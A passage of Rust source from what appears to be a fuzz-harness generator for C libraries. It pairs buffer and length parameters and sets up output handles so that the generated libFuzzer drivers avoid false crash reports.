    /// init step to guard the op-loop + teardown on the constructor succeeding.
    is_status_return: bool,
    result_name: String,
    /// True for every repeated occurrence of the requested endpoint in a mined
    /// protocol, so external drivers still delimit target execution correctly.
    marks_target: bool,
    /// Index of a configuration parameter bound to the current live receiver
    /// (typically a user-data/context pointer). Object-topology calls substitute
    /// their own handle at this position rather than retaining the primary.
    callback_context_arg: Option<usize>,
    /// Safe comparison against a previously declared protocol result.
    #[serde(skip_serializing_if = "Option::is_none")]
    condition: Option<String>,
    /// The parameters as declared, naming the argument-trace lines.
    #[serde(skip)]
    declared: Vec<crate::arg_trace::Declared>,
    /// Decode and argument-trace statements (see [`crate::arg_trace`]), set
    /// once the whole sequence context is built.
    decode: Vec<String>,
    after: Vec<String>,
}

#[derive(Debug, Serialize)]
struct CExpertStreamPump {
    open_step: CSequenceStepEmission,
    header_step: CSequenceStepEmission,
    data_step: CSequenceStepEmission,
    #[serde(skip_serializing_if = "Option::is_none")]
    skip_step: Option<CSequenceStepEmission>,
    data_buffer_name: String,
    data_buffer_bytes: usize,
    entry_cap: usize,
    data_cap: usize,
}

#[derive(Debug, Serialize)]
struct CExpertOutputDrain {
    target_step: CSequenceStepEmission,
    output_value: String,
    output_pointer: String,
    cleanup_name: String,
    cleanup_param_type: String,
    terminal_field: String,
    terminal_value: String,
    success_nonzero: bool,
    iteration_cap: usize,
}

#[derive(Debug, Serialize)]
struct CProtocolObjectEmission {
    handle_name: String,
    constructor: CSequenceStepEmission,
    constructor_uses_parent: bool,
    protocol_steps: Vec<CSequenceStepEmission>,
    #[serde(skip_serializing_if = "Option::is_none")]
    end_step: Option<CSequenceStepEmission>,
}

#[derive(Debug, Serialize)]
struct CCallbackActionEmission {
    name: String,
    handle_param_type: String,
    args: Vec<String>,
}

/// Drop a callback param's leading `typedef …;` line from its support code (the
/// header the harness includes already declares that type). Only the first line
/// — emitted by `build_callback_trampoline` as `typedef …;\n<trampoline def>` —
/// is removed; non-callback support (no leading `typedef `) is returned
/// unchanged. The trampoline definition and the cast assignment keep working
/// because they reference the header's typedef.
fn strip_redundant_callback_typedef(mut param: CParamEmission) -> CParamEmission {
    let stripped = param.support.as_deref().and_then(|support| {
        let rest = support.strip_prefix("typedef ")?;
        let (typedef_line, body) = rest.split_once('\n')?;
        // An INLINE (anonymous) function-pointer param — `void (*cb)(...)`,
        // md4c's `md_html` — has no project typedef behind it: the synthesized
        // `_bhf_cb_<name>` typedef is the ONLY declaration of the callback's decl
        // type, and the included header cannot supply it. Dropping it would leave
        // the decl referencing an undeclared `_bhf_cb_*` type (failed_build). Only a
        // typedef that re-declares a header-NAMED callback type (inih's `ini_handler`)
        // is the redundant redefinition this strip targets; keep the synthesized one.
        if typedef_line.contains("_bhf_cb_") {
            return None;
        }
        Some(body.to_owned())
    });
    if let Some(body) = stripped {
        param.support = Some(body);
    }
    param
}

/// Walk the parameter list and, for adjacent (raw-buffer, length) pairs,
/// emit a coherent pair decoder so both parameters describe the *same* bytes
/// fed by libFuzzer. Real fuzz APIs (cJSON_ParseWithLength, parse(uint8_t*,
/// size_t), ...) require the length to match the buffer; emitting two
/// independent decoders means random length values that don't match the
/// random buffer length, which manifests as spurious heap-buffer-overflow
/// findings.
/// True when a C return type denotes `void`, including when wrapped in an
/// export-visibility macro that expands to its argument (e.g. libyaml's
/// `YAML_DECLARE(void)` -> `void`). Binding such a call in a `<type> R = ...`
/// declaration is illegal ("variable has incomplete type 'void'"), so the
/// result must not be captured.
/// True when a return type is a plain SIGNED-INTEGER status / error code, where the
/// universal C convention is 0 == success and non-zero == failure (microtar's
/// `mtar_open` -> `MTAR_ESUCCESS == 0`). Used to guard a sequence harness's op-loop
/// and teardown on the constructor succeeding (#12). Conservative: only bare
/// signed-int spellings, so a pointer/handle/unsigned/void return is never treated
/// as a 0==success status (where a `!= 0` guard would be wrong).
fn c_type_is_status_int(return_type: &str) -> bool {
    let t = return_type.trim().trim_start_matches("const ").trim();
    matches!(
        t,
        "int"
            | "signed int"
            | "int32_t"
            | "int64_t"
            | "long"
            | "signed long"
            | "long int"
            | "long long"
            | "intmax_t"
            | "ssize_t"
            | "ptrdiff_t"
    )
}

fn c_return_is_void(return_type: &str) -> bool {
    let trimmed = return_type.trim();
    if trimmed == "void" {
        return true;
    }
    // `IDENT(void)` — an export/visibility macro wrapping a void return.
    if let Some(open) = trimmed.find('(') {
        if let Some(inner) = trimmed.strip_suffix(')') {
            let macro_name = trimmed[..open].trim();
            let arg = inner[open + 1..].trim();
            if !macro_name.is_empty()
                && macro_name
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '_')
                && arg == "void"
            {
                return true;
            }
        }
    }
    false
}

/// The struct/union spellings whose FULL definition is visible to the harness
/// translation unit, derived from the harness's type defs (which, for a non-static
/// target, are the INCLUDED headers + the tree-wide flat-POD fallback — never the
/// target `.c`'s own body). A handle whose struct is merely forward-declared in the
/// headers and fully defined only in a non-included `.c` (tidwall/hashmap.c's
/// `struct hashmap`) is therefore ABSENT here, so the opaque-handle lifecycle path
/// refuses to stack-allocate it and skips the target instead of emitting an illegal
/// incomplete-type declaration (GAP #6). The spellings match the resolver's opaque
/// `raw` form (`struct X` / `union X`, plus the bare tag for typedef'd aggregates).
fn header_complete_aggregate_spellings(type_defs: &[c_parser::CTypeDefs]) -> HashSet<String> {
    let mut set = HashSet::new();
    for defs in type_defs {
        for s in defs.structs.iter().filter(|s| s.complete) {
            set.insert(format!("struct {}", s.name));
            set.insert(format!("union {}", s.name));
            set.insert(s.name.clone());
        }
    }
    set
}

#[allow(clippy::too_many_arguments)]
fn build_param_decoders(
    params: &[CParameter],
    registry: &TypeRegistry,
    lifecycle: &[CHandleLifecycle],
    header_complete: Option<&HashSet<String>>,
    nul_terminate_input_buffers: bool,
    variadic: bool,
    limits: DecoderLimits,
    // Enclosing function name (#25): when it is a file LOADER (load_file/read_file/
    // parse_file/...), a `path`/`path_`/`source`/`uri` string param is a filesystem
    // PATH whose CONTENT is the fuzz input (driven via a tempfile), not an in-band
    // string — otherwise the loader ENOENTs and the parser never runs.
    function_name: &str,
    // Force-fuzz mode (`auto --force`). When true, a parameter the type-directed
    // decoders REJECT gets a best-effort compiling driver instead of erroring the
    // whole target out as `unsupported_params`. Default-path callers pass `false`,
    // so their emission is byte-for-byte unchanged.
    force: bool,
) -> Result<Vec<CParamEmission>, HarnessGenError> {
    // Normalise parameter names to bare identifiers (a mis-split top-level
    // pointer cv-qualifier `const T * const name` parsed as name = "const name"
    // would emit an illegal `func(const name)`), and strip parameter-attribute
    // decoration macros from the type (`XXH_NOESCAPE XXH3_state_t *`) so they do
    // not pollute type resolution and turn a real type into an opaque skip.
    let params = normalized_c_params(params);
    let params = &params[..];
    let mut out = Vec::with_capacity(params.len());
    let mut i = 0;
    // A function that takes an untrusted (raw byte buffer, length) pair is a
    // parser; its other non-const struct-pointer params are outputs the parser
    // fills, not fuzz inputs. Detect the pair once up front so those out-params
    // get a zeroed scratch instead of starving the buffer with field synthesis.
    let has_raw_buffer_pair = (0..params.len().saturating_sub(1)).any(|j| {
        is_raw_buffer_param(&params[j].c_type, registry)
            && (is_length_param(&params[j + 1].c_type)
                || (registry_resolves_to_length(&params[j + 1].c_type, registry)
                    && looks_like_count_name(&params[j + 1].name)))
    });
    // Campaign #9: a raw byte buffer anywhere in the signature means an unpaired
    // integer in/out pointer is, in practice, an index/cursor the callee uses to
    // walk that buffer (qoi_read_32's `int *p` -> `bytes[(*p)++]`). Fuzzing it
    // full-range against the Size-bounded buffer is a guaranteed heap-OOB on
    // short/0-byte input. Pin such an index to 0 (the caller's seed) instead.
    let has_byte_buffer = params
        .iter()
        .any(|p| is_raw_buffer_param(&p.c_type, registry));
    // Whether a `(buffer, length)` pair was bound to the input: optional
    // metadata after it is passed as NULL (below). A later pair is bound too:
    // `slice_input_units` gives it bytes of its own.
    let mut pair_consumed = false;
    // The parameters each iteration decodes together, so every buffer of the
    // call can be given its own bytes once the call is decoded.
    let mut units: Vec<std::ops::Range<usize>> = Vec::new();
    let mut unit_start = 0;
    while i < params.len() {
        if out.len() > unit_start {
            units.push(unit_start..out.len());
        }
        unit_start = out.len();
        // libarchive documents this as an I/O buffer size, not semantic input.
        // Experts use a stable non-zero block (commonly 10 KiB); fuzzing zero or
        // tiny values makes valid file-backed seeds fail in setup and spends
        // mutation energy on buffering rather than archive structure.
        if is_exact_libarchive_file_reader_open(function_name)
            && params[i].name.to_ascii_lowercase().contains("block_size")
            && (is_length_param(&params[i].c_type)
                || registry_resolves_to_length(&params[i].c_type, registry))
        {
            let ty = emit_c_type(&params[i].c_type);
            out.push(CParamEmission {
                support: None,
                decl: format!("{ty} {} = ({ty})10240", params[i].name),
                arg: params[i].name.clone(),
                c_type: ty,
                free: None,
            });
            i += 1;
            continue;
        }
        // Streaming decoders commonly expose an in/out count followed by an
        // in/out byte cursor (`size_t *available_in, const uint8_t **next_in` and
        // `size_t *available_out, uint8_t **next_out`). The count and storage
        // must be emitted together: fuzzing the count independently from the
        // pointer fabricates an out-of-bounds read/write before target logic is
        // reached. The const cursor borrows Data; the mutable cursor owns a
        // bounded output buffer.
        if i + 1 < params.len()
            && is_length_pointer_param(&params[i].c_type)
            && byte_double_pointer_kind(&params[i + 1].c_type).is_some()
            && looks_like_stream_count_cursor_pair(&params[i], &params[i + 1])
        {
            let (len_decl, cursor_decl) = pair_stream_count_byte_cursor(&params[i], &params[i + 1]);
            out.push(len_decl);
            out.push(cursor_decl);
            i += 2;
            pair_consumed = true;
            continue;
        }
        // Some public APIs spell the same ownership contracts in the reverse
        // order: `(input_size, const input_buffer, output_size*, output_buffer)`.
        // BrotliDecoderDecompress is the representative case. Treating those
        // four values independently makes the input length a tiny fuzz-derived
        // prefix and initializes the output size to the input size instead of
        // the allocated output capacity, leaving much of the decoder
        // unreachable compared with an expert harness.
        if i + 1 < params.len()
            && is_length_param(&params[i].c_type)
            && is_raw_buffer_param(&params[i + 1].c_type, registry)
            && looks_like_reverse_input_length_buffer_pair(&params[i], &params[i + 1])
        {
            let (len_decl, buf_decl) = pair_input_length_buffer(&params[i], &params[i + 1]);
            out.push(len_decl);
            out.push(buf_decl);
            i += 2;
            pair_consumed = true;
            continue;
        }
        if i + 1 < params.len()
            && is_length_pointer_param(&params[i].c_type)
            && is_output_buffer_param(&params[i + 1].c_type, registry)
            && looks_like_reverse_output_length_buffer_pair(
                &params[i],
                &params[i + 1],
                function_name,
            )
        {
            let (len_decl, buf_decl) =
                pair_output_length_buffer(&params[i], &params[i + 1], function_name);
            out.push(len_decl);
            out.push(buf_decl);
            i += 2;
            continue;
        }
        // Two adjacent pointers that BRACKET one buffer (`const char *ptr,
        // const char *end`). Expat's scanners and `matchkey(start, end, key)`
        // walk `for (; start != end; start++)`. Decoding them as two independent
        // allocations makes that walk run off one heap block toward an unrelated
        // address, which ASan reports as a heap-buffer-overflow in correct
        // library code — measured as false findings on libexpat. Bind both ends
        // to the same libFuzzer span.
        if i + 1 < params.len() && is_begin_end_pointer_pair(&params[i], &params[i + 1]) {
            let (begin_decl, end_decl) = pair_begin_end_span(&params[i], &params[i + 1]);
            out.push(begin_decl);
            out.push(end_decl);
            i += 2;
            pair_consumed = true;
            continue;
        }
        // The pointed-to value becomes the buffer's capacity, so it needs the
        // same name evidence as every other length: `emit_at(char *buf, size_t
        // *offset)` must not start writing at the end of the allocation.
        if i + 1 < params.len()
            && is_output_buffer_param(&params[i].c_type, registry)
            && is_length_pointer_param(&params[i + 1].c_type)
            && length_name_fits_buffer(&params[i], &params[i + 1])
        {
            let (buf_decl, len_decl) =
                pair_output_buffer_length(&params[i], &params[i + 1], function_name);
            out.push(buf_decl);
            out.push(len_decl);
            i += 2;
            continue;
        }
        // An untrusted INPUT buffer paired with a length POINTER (`mz_uncompress2`'s
        // `const unsigned char *pSource, mz_ulong *pSource_len`, where `*pSource_len`
        // is the source length the callee reads). Bind `*length` to the actual
        // buffer size; fuzzing it independently lets `*length` exceed the buffer so
        // the callee reads past it — a spurious heap-buffer-overflow that is a
        // harness artifact, not a real bug. The output-buffer arm above already
        // claimed any non-const (writable) buffer, so this is the const-input case.
        //
        // Gate on the pointer param's NAME looking like a length (as the count /
        // typed-array arms do): a trailing `int *` is just as often an out-param
        // error/status flag (`te_interp(const char *expr, int *error)`,
        // `strtol`-style `int *err`) as a length. Mis-pairing those bound `*error`
        // to Size AND passed the `const char *` buffer as the RAW, non-NUL-terminated
        // `Data` span — so a C-string parser (te_interp -> next_token) read past the
        // buffer end, a systematic heap-buffer-overflow FALSE POSITIVE. Without the
        // pair, the string falls through to the NUL-terminating `bhf_c_string` decoder.
        if i + 1 < params.len()
            && is_raw_buffer_param(&params[i].c_type, registry)
            && is_length_pointer_param(&params[i + 1].c_type)
            && looks_like_count_name(&params[i + 1].name)
        {
            let (buf_decl, len_decl) = pair_input_buffer_length_pointer(&params[i], &params[i + 1]);
            out.push(buf_decl);
            out.push(len_decl);
            i += 2;
            pair_consumed = true;
            continue;
        }
        if i + 1 < params.len()
            && is_output_buffer_param(&params[i].c_type, registry)
            && is_length_param(&params[i + 1].c_type)
            && looks_like_output_capacity_pair(&params[i], &params[i + 1], function_name)
        {
            let (buf_decl, len_decl) =
                pair_output_buffer_capacity(&params[i], &params[i + 1], function_name);
            out.push(buf_decl);
            out.push(len_decl);
            i += 2;
            continue;
        }
        if i + 1 < params.len()
            && is_raw_buffer_param(&params[i].c_type, registry)
            && (is_length_param(&params[i + 1].c_type)
                || (registry_resolves_to_length(&params[i + 1].c_type, registry)
                    && looks_like_count_name(&params[i + 1].name)))
            // Require NAME evidence on the LENGTH before binding (buffer, Size):
            // the trailing int must be count-shaped. Without this,
            // `(const char *file, int line)` mis-paired as (buffer, length) — a
            // heap-buffer-overflow false positive (log_log). A buffer-shaped
            // pointer name is not evidence: `(src, offset, size)` bound `offset`
            // to Size. Unnamed parameters still pair on binary-pointer evidence.
            && (looks_like_count_name(&params[i + 1].name)
                || (is_synthetic_param_name(&params[i].name)
                    && is_synthetic_param_name(&params[i + 1].name)
                    && (looks_like_explicit_binary_pointer(&params[i].c_type)
                        || looks_like_in_memory_input_function(function_name))))
        {
            let (buf_decl, len_decl) =
                pair_buffer_length(&params[i], &params[i + 1], nul_terminate_input_buffers);
            out.push(buf_decl);
            out.push(len_decl);
            i += 2;
            pair_consumed = true;
            continue;
        }
        // A plural file-path vector is NULL-terminated, not paired with the
        // following scalar. libarchive's
        // `archive_read_open_filenames(a, filenames, block_size)` exposed both
        // failure modes of treating it as `(string_array, count)`: `block_size`
        // was replaced with the number of strings, and a full N-element array
        // had no N+1 NULL sentinel for the callee's walk. Model the expert setup
        // directly: one real temp file containing the complete fuzz input and a
        // terminating NULL. The following block size remains independently
        // decoded as the API intends.
        if crate::c_decoders::is_file_io_function_name(function_name)
            && looks_like_plural_file_path_name(&params[i].name)
        {
            if let Some(paths) = file_path_array_param(&params[i]) {
                out.push(paths);
                i += 1;
                continue;
            }
        }
        // Array of C-strings + element count (cJSON `cJSON_CreateStringArray(const
        // char *const *strings, int count)`). A bare `char **` decoder hands the
        // callee a ONE-element string cursor while `count` is fuzzed independently,
        // so the callee reads `strings[1..count]` out of bounds — a spurious
        // overflow. Allocate `count` decoded strings so the array and its length
        // agree. (Draws the count from the cursor, so not gated by `pair_consumed`.)
        // An index into the array (`(char **names, int index)`) is not its
        // length: sizing the array by it put `names[index]` one past the end.
        if i + 1 < params.len()
            && crate::c_decoders::char_double_pointer_constness(&params[i].c_type).is_some()
            && (is_length_param(&params[i + 1].c_type)
                || (registry_resolves_to_length(&params[i + 1].c_type, registry)
                    && looks_like_count_name(&params[i + 1].name)))
            && !looks_like_offset_name(&params[i + 1].name)
        {
            let (arr_decl, count_decl) = pair_string_array_count(&params[i], &params[i + 1]);
            out.push(arr_decl);
            out.push(count_decl);
            i += 2;
            continue;
        }
        // The same typed-array/count contract appears in reverse order in
        // POSIX-style APIs (`size_t nmatch, regmatch_t *pmatch`). A scalar count
        // decoded independently from a one-element struct scratch lets the
        // callee write `pmatch[1..nmatch]` out of bounds. Declare the backing
        // array alongside the count while preserving argument order.
        if i + 1 < params.len()
            && is_length_param(&params[i].c_type)
            && looks_like_count_name(&params[i].name)
            && is_typed_array_pointer(&params[i + 1].c_type, registry)
        {
            let (count_decl, arr_decl) =
                pair_reverse_typed_array_count(&params[i], &params[i + 1], registry, limits);
            out.push(count_decl);
            out.push(arr_decl);
            i += 2;
            continue;
        }
        // Typed-element array + element count (jsmn's `jsmntok_t *tokens,
        // num_tokens`; `T *items, size_t n`). The byte-buffer pairs above only
        // catch char*/uint8_t* buffers; a non-byte element array synthesised
        // INDEPENDENTLY of its count hands the callee a 1-element fabricated array
        // with a huge fuzzed count, so it indexes far out of bounds — a spurious
        // heap/stack-buffer-overflow that is an isolation artifact, not a real bug
        // (libde265 printBlk, cgltf's bundled jsmn_parse). Allocate `count`
        // elements so the array and its length agree; only a real off-by-one
        // survives. (Draws the count from the cursor, not Data/Size, so it is not
        // gated by `pair_consumed`.)
        if i + 1 < params.len()
            && is_typed_array_pointer(&params[i].c_type, registry)
            && (is_length_param(&params[i + 1].c_type)
                || registry_resolves_to_length(&params[i + 1].c_type, registry))
            && looks_like_count_name(&params[i + 1].name)
        {
            let (arr_decl, count_decl) =
                pair_typed_array_count(&params[i], &params[i + 1], registry, limits);
            out.push(arr_decl);
            out.push(count_decl);
            i += 2;
            continue;
        }
        // Out-param of a parser: a `T **` OUTPUT HANDLE (the callee heap-allocates
        // a `T` and stores its pointer at `*out` — `cgltf_parse(..., cgltf_data
        // **out_data)`) gets a NULL scratch pointer passed by address; a `T *`
        // out-param struct gets a zeroed scratch. Either way it consumes no cursor,
        // so the whole input feeds the buffer (instead of fabricating it and
        // starving the parser, or being rejected as not-drivable).
        if has_raw_buffer_pair {
            if let Some(scratch) =
                out_param_handle_scratch(&params[i].c_type, &params[i].name, registry, lifecycle)
            {
                out.push(scratch);
                i += 1;
                continue;
            }
            if let Some(scratch) =
                out_param_struct_scratch(&params[i].c_type, &params[i].name, registry, lifecycle)
            {
                out.push(scratch);
                i += 1;
                continue;
            }
            if let Some(scratch) =
                parser_config_struct_scratch(&params[i].c_type, &params[i].name, registry)
            {
                out.push(scratch);
                i += 1;
                continue;
            }
        }
        // An in-memory parser commonly accepts optional metadata after its
        // canonical `(buffer, length)` pair: a base URL/URI and an explicit
        // character encoding. Maintained callers pass NULL to request automatic
        // detection/default resolution. Fabricating a non-NULL random string is
        // not extra input coverage; it forces nearly every execution through an
        // invalid-encoding or malformed-base early exit (xmlReadMemory is the
        // representative shape). Restrict this to a parser that already consumed
        // a real buffer/length pair, so a standalone URL/encoding API remains
        // fuzzable.
        if pair_consumed
            && looks_like_in_memory_input_function(function_name)
            && is_nullable_memory_metadata_param(&params[i])
        {
            let ty = emit_c_type(&params[i].c_type);
            out.push(CParamEmission {
                support: None,
                decl: format!("{ty} {} = NULL", params[i].name),
                arg: params[i].name.clone(),
                c_type: ty,
                free: None,
            });
            i += 1;
            continue;
        }
        // A printf-style FORMAT parameter of a VARIADIC function: the last fixed
        // `char *` immediately before the `...` (the parser drops the ellipsis but
        // records `variadic`). The harness passes no matching varargs, so a fuzzed
        // `%s`/`%n` would make vfprintf read a garbage vararg and crash — a harness
        // format/argument mismatch FALSE POSITIVE (log.c log_log). Neutralise its
        // specifiers with bhf_c_format_string. This complements the NAME-based
        // (fmt/format) detection in select_c_decoder, catching custom loggers like
        // `void my_log(const char *message, ...)`. Conservative: only the final
        // parameter, only a plain `char *`, and never a file-PATH-named one (which
        // keeps its temp-file driver).
        if variadic
            && i + 1 == params.len()
            && crate::c_decoders::is_plain_char_ptr_type(&params[i].c_type)
            && !crate::c_decoders::is_file_path_param_name(&params[i].name)
        {
            let is_const = params[i].c_type.trim_start().starts_with("const")
                || params[i].c_type.contains("char const");
            out.push(crate::c_decoders::c_format_string_param(
                &params[i].name,
                is_const,
            ));
            i += 1;
            continue;
        }
        // Campaign #25: a file-LOADER's path string (pugixml `load_file(const char
        // *path_)`) — placed AFTER the (buffer, length) pairing so a `(source, len)`
        // in-band buffer still pairs, but a LONE path/path_/source/uri string in a
        // file-loader is driven via a tempfile whose CONTENT is the fuzz input.
        if crate::c_decoders::is_file_io_function_name(function_name)
            && crate::c_decoders::is_plain_char_ptr_type(&params[i].c_type)
            && crate::c_decoders::is_loader_file_path_param_name(&params[i].name)
        {
            let is_const = params[i].c_type.trim_start().starts_with("const")
                || params[i].c_type.contains("char const");
            out.push(crate::c_decoders::file_path_param(
                &params[i].name,
                is_const,
            ));
            i += 1;
            continue;
        }
        // Campaign #9: an unpaired integer in/out pointer (index/cursor) in a
        // function that also takes a raw byte buffer is pinned to 0 — see
        // `integer_index_out_pointer`. Placed AFTER the (buffer, length-pointer)
        // pairing arms so a genuine length output pointer still pairs first.
        if has_byte_buffer {
            if let Some(scratch) = integer_index_out_pointer(&params[i].c_type, &params[i].name) {
                out.push(scratch);
                i += 1;
                continue;
            }
        }
        let emission = match header_complete {
            // The C `auto` path supplies a header-completeness oracle so an opaque
            // handle whose struct is defined only in a non-included `.c`
            // (tidwall/hashmap.c) is skipped instead of stack-allocated as an
            // incomplete type (GAP #6). The permissive variant keeps the legacy
            // behavior for callers that pass none (e.g. the sequence path).
            Some(hc) => select_c_decoder_with_lifecycle_strict_with_limits(
                &params[i].c_type,
                &params[i].name,
                registry,
                lifecycle,
                hc,
                limits,
            ),
            None => select_c_decoder_with_lifecycle_with_limits(
                &params[i].c_type,
                &params[i].name,
                registry,
                lifecycle,
                limits,
            ),
        }
        .or_else(|err| {
            if force {
                Ok(crate::c_decoders::best_effort_param_emission(
                    &params[i].c_type,
                    &params[i].name,
                ))
            } else {
                Err(HarnessGenError::UnsupportedParamType(format!(
                    "C parameter '{}' of type '{}' has no byte-buffer decoder \
                     after struct synthesis: {err}",
                    params[i].name, params[i].c_type,
                )))
            }
        })?;
        out.push(emission);
        i += 1;
    }
    if out.len() > unit_start {
        units.push(unit_start..out.len());
    }
    crate::arg_trace::slice_input_units(&mut out, &units, crate::buffer_len_dimension_enabled());
    Ok(out)
}

/// The parameters as the decoders see them: bare identifier names and types
/// without decoration macros.
fn normalized_c_params(params: &[CParameter]) -> Vec<CParameter> {
    params
        .iter()
        .enumerate()
        .map(|(i, p)| {
            // Defensive: a function-pointer param whose declarator leaked into the
            // name (`(*cb)(args)` with c_type collapsed to the bare return type)
            // is rebuilt into the canonical funcptr model so it routes through the
            // trampoline decoder rather than the broken buffer-init splice.
            if let Some((fname, ftype)) =
                crate::c_decoders::recover_leaked_funcptr_param(&p.name, &p.c_type)
            {
                return CParameter {
                    name: fname,
                    c_type: ftype,
                };
            }
            CParameter {
                name: crate::c_decoders::sanitize_or_synthesize_param_name(&p.name, i),
                c_type: crate::c_decoders::strip_type_decoration(&p.c_type),
            }
        })
        .collect()
}

/// The argument-trace plan for a C call's parameter emissions (see
/// [`crate::arg_trace`]).
pub(crate) fn c_trace_plan(
    prefix: &str,
    call: &str,
    index_base: usize,
    params: &[CParameter],
    emissions: &[CParamEmission],
    registry: &TypeRegistry,
) -> crate::arg_trace::DecodePlan {
    let declared: Vec<crate::arg_trace::Declared> = normalized_c_params(params)
        .into_iter()
        .map(|p| crate::arg_trace::Declared::new(p.name, p.c_type))
        .collect();
    crate::arg_trace::plan(
        &crate::arg_trace::Group {
            lang: crate::arg_trace::Lang::C,
            prefix,
            call,
            role: crate::arg_trace::Role::Param,
            index_base,
            registry: Some(registry),
            defer_input: false,
            fresh_cursor: true,
        },
        emissions,
        &declared,
    )
}

/// A non-const pointer to a concrete (declarable) struct/union, in a function
/// that also takes an untrusted `(buffer, length)` pair, is the parser's OUTPUT
/// handle: the callee overwrites it by parsing the buffer
/// (`drwav_init_memory(drwav *pWav, const void *data, size_t n)`,
/// `qoa_decode(const unsigned char *bytes, int size, qoa_desc *file)`).
/// Fabricating it field-by-field from the fuzz cursor is wrong twice over: it
/// spends the input on a struct the callee immediately overwrites — starving the
/// buffer, the real attack surface, so the parser only ever sees garbage and
/// bounces off its magic check (drwav fuzzed at 10 edges) — and risks a false
/// crash from a fuzzed field that survives init. Provide a zeroed scratch
/// instance instead; it consumes NO cursor, so the whole input feeds the buffer.
///
/// Conservative: only a non-const pointee (a `const` struct* is a genuine input
/// the callee reads) that resolves to a concrete struct/union (so it can be
/// stack-declared and `sizeof`'d). Opaque/forward-declared types fall through to
/// the normal lifecycle path.
/// A `T **` OUTPUT-HANDLE parameter of a parser (`cgltf_parse(..., cgltf_data
/// **out_data)`): the callee heap-allocates a `T` and stores its pointer at
/// `*out`. Provide a NULL `T *` scratch and pass its address — consumes no fuzz
/// cursor so the whole input feeds the buffer. Without this the `T **` was
/// rejected as "not safely drivable", so the canonical `parse(data, size, T
/// **out)` entry point (the REAL parser) could not be auto-harnessed at all.
/// Conservative: only a non-const pointer whose pointee is itself a pointer.
fn out_param_handle_scratch(
    c_type: &str,
    name: &str,
    registry: &TypeRegistry,
    lifecycle: &[CHandleLifecycle],
) -> Option<CParamEmission> {
    let canonical = canonical_c_type(c_type);
    if canonical
        .split_whitespace()
        .any(|t| t == "const" || t == "volatile")
    {
        return None;
    }
    let inner_ptr = registry.pointer_base_spelling(c_type)?;
    let inner_ptr = inner_ptr.trim();
    if !inner_ptr.ends_with('*') {
        return None; // pointee is not itself a pointer -> not a `T **`
    }
    let local = format!("_bhf_out_{name}");
    // The callee heap-allocates a `T` and stores its pointer at `*out`. If a
    // paired deallocator for `T` is known — discovered CLI-side from the headers
    // and carried as a delete-only lifecycle entry for the handle type — free the
    // result after the call. Without it, the out-param analog of an unfreed
    // return value leaks on EVERY valid input (a successful parse), flooding a
    // CWE-401 false positive for the canonical `parse(data, size, T **out)` shape.
    // Guarded by `if (local)`: the scratch stays NULL when the parse fails, and
    // not every deallocator is NULL-safe.
    let inner_base =
        crate::c_decoders::normalize_handle_key(inner_ptr.trim_end_matches('*').trim());
    let free = lifecycle
        .iter()
        .find(|h| crate::c_decoders::normalize_handle_key(&h.handle_type) == inner_base)
        .and_then(|h| h.delete.as_deref())
        .map(|del| format!("if ({local}) {del}({local})"));
    Some(CParamEmission {
        support: None,
        decl: format!("{inner_ptr} {local} = 0"),
        arg: format!("&{local}"),
        c_type: format!("{inner_ptr} *"),
        free,
    })
}

/// Whether a resolved struct/union `shape` contains a function-pointer field
/// (directly, in an array, or in a nested struct/union). Such a struct must not
/// be zero-memset as a scratch argument — NULL function pointers the callee
/// dispatches through cause a self-inflicted NULL-deref false positive
/// (libcbor `cbor_callbacks`). Depth-bounded to stay total on recursive types.
fn struct_has_fn_pointer_field(shape: &TypeShape, registry: &TypeRegistry, depth: usize) -> bool {
    if depth > 8 {
        return false;
    }
    let fields = match shape {
        TypeShape::Struct { fields, .. } | TypeShape::Union { fields, .. } => fields,
        _ => return false,
    };
    fields
        .iter()
        .any(|f| field_shape_has_fn_pointer(&f.shape, registry, depth))
}

fn field_shape_has_fn_pointer(shape: &TypeShape, registry: &TypeRegistry, depth: usize) -> bool {
    match shape {
        TypeShape::FuncPtr => true,
        TypeShape::Array { elem, .. } => field_shape_has_fn_pointer(elem, registry, depth + 1),
        TypeShape::Struct { .. } | TypeShape::Union { .. } => {
            struct_has_fn_pointer_field(shape, registry, depth + 1)
        }
        _ => false,
    }
}

fn out_param_struct_scratch(
    c_type: &str,
    name: &str,
    registry: &TypeRegistry,
    lifecycle: &[CHandleLifecycle],
) -> Option<CParamEmission> {
    let canonical = canonical_c_type(c_type);
    // A const/volatile pointee is read by the callee — never zero it out.
    if canonical
        .split_whitespace()
        .any(|t| t == "const" || t == "volatile")
    {
        return None;
    }
    let base = registry.pointer_base_spelling(c_type)?;
    let base = base.trim();
    let shape = registry.resolve(base);
    if !matches!(shape, TypeShape::Struct { .. } | TypeShape::Union { .. }) {
        return None;
    }
    // Campaign fix: a struct/union carrying function-pointer fields (libcbor
    // cbor_callbacks) must NOT be zero-memset — that leaves NULL fn pointers the
    // callee dispatches through (a self-inflicted NULL-deref FP). Fall through to
    // the struct-field decoder, which synthesizes no-op trampolines for them.
    if struct_has_fn_pointer_field(&shape, registry, 0) {
        return None;
    }
    let local = format!("_bhf_out_{name}");
    let key = crate::c_decoders::normalize_handle_key(base);
    let object_lifecycle = lifecycle.iter().find(|entry| {
        !entry.init_returns_handle
            && crate::c_decoders::normalize_handle_key(&entry.handle_type) == key
    });
    let decl = match object_lifecycle.and_then(|entry| entry.init.as_deref()) {
        Some(init) => {
            format!("{base} {local}; memset(&{local}, 0, sizeof {local}); (void){init}(&{local})")
        }
        None => format!("{base} {local}; memset(&{local}, 0, sizeof {local})"),
    };
    // An explicitly initialized in-place object remains valid for destruction
    // even when the parser reports malformed input. This is the ordinary
    // `result_init(&r); parse(&r,...); result_destroy(&r)` contract used by
    // msgpack and similar APIs.
    let free = object_lifecycle
        .filter(|entry| entry.init.is_some())
        .and_then(|entry| entry.delete.as_deref())
        .map(|delete| format!("{delete}(&{local})"));
    Some(CParamEmission {
        support: None,
        decl,
        arg: format!("&{local}"),
        c_type: format!("{base} *"),
        free,
    })
}

/// A parser's CONFIG / options struct (`const cgltf_options *`) sitting beside a
/// `(data, size)` buffer pair: the attack surface is the DATA buffer, not the
/// caller's configuration, so feed library defaults (a zeroed struct) instead of
/// fabricating the config from fuzz bytes. Fuzzing the config invents states no
/// caller produces — a fuzzed `cgltf_options.json_token_count` made `cgltf_parse`
/// allocate ~55 GB (`sizeof(jsmntok_t) * json_token_count`, CWE-789) before a
/// single byte of glTF was parsed: a harness artifact reported "critical", not a
/// target bug. Mirrors [`out_param_struct_scratch`] but accepts the const-qualified
/// config (still only a concrete, declarable struct/union pointee). Gated to
